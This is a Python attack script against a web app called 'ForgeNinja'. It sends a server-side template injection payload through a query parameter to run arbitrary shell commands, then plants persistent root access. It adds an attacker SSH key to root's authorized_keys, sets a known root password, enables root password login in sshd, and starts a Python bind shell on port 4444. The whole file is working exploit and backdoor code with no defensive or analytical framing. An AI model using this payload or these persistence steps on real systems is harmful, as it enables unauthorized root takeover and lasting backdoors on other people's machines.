#!/usr/bin/env python3
"""Set up root SSH access + bind shell on ForgeNinja target via SSTI RCE."""
import base64
import urllib.parse

import requests

TARGET = "http://172.17.2.217:3002"
PUBKEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGFl0sgWS9WAL2lY6Ps3SqXRgur7oXLh7V5Hv60qdT/H forgeninja-root"


def run(cmd: str, timeout: int = 60) -> str:
    b64 = base64.b64encode(cmd.encode()).decode()
    inner = "__import__('os').popen(__import__('base64').b64decode('%s').decode()).read()" % b64
    payload = "{{ self.__init__.__globals__.__builtins__.eval(\"" + inner + "\") }}"
    url = TARGET + "/?name=" + urllib.parse.quote(payload, safe='')
    r = requests.get(url, timeout=timeout)
    body = r.text
    if body.startswith("Hello "):
        body = body[len("Hello "):]
    if body.endswith("!"):
        body = body[:-1]
    return body


def main():
    # 1. Add SSH pubkey for root
    print("[*] Adding SSH key to /root/.ssh/authorized_keys ...")
    cmd = f"mkdir -p /root/.ssh; chmod 700 /root/.ssh; echo '{PUBKEY}' >> /root/.ssh/authorized_keys; chmod 600 /root/.ssh/authorized_keys; echo KEY_ADDED"
    print(run(cmd))

    # 2. Set root password
    print("[*] Setting root password ...")
    cmd = "echo 'root:ForgeNinja123!' | chpasswd; echo PASS_SET"
    print(run(cmd))

    # 3. Enable PermitRootLogin
    print("[*] Enabling PermitRootLogin ...")
    cmd = "echo 'PermitRootLogin yes' > /etc/ssh/sshd_config.d/99-root.conf; echo 'PasswordAuthentication yes' >> /etc/ssh/sshd_config.d/99-root.conf; echo CONF_WRITTEN"
    print(run(cmd))

    # 4. Restart sshd
    print("[*] Restarting sshd ...")
    cmd = "systemctl restart sshd 2>&1; echo SSHD_RESTARTED"
    print(run(cmd))

    # 5. Open a persistent bind shell on port 4444 as backup
    print("[*] Opening bind shell on port 4444 ...")
    bind = (
        "python3 -c \"import socket,subprocess,os;"
        "s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);"
        "s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1);"
        "s.bind(('0.0.0.0',4444));s.listen(5);"
        "exec('while True:\\n c,a=s.accept();\\n os.dup2(c.fileno(),0);os.dup2(c.fileno(),1);os.dup2(c.fileno(),2);"
        "subprocess.call([\\\"/bin/bash\\\",\\\"-i\\\"]);c.close()')\""
    )
    cmd = f"nohup {bind} >/dev/null 2>&1 & echo BIND_SHELL_STARTED"
    print(run(cmd))

    # 6. Verify listening ports
    print("[*] Verifying ...")
    print(run("ss -tlnp 2>/dev/null | grep -E ':(22|4444)'"))


if __name__ == "__main__":
    main()
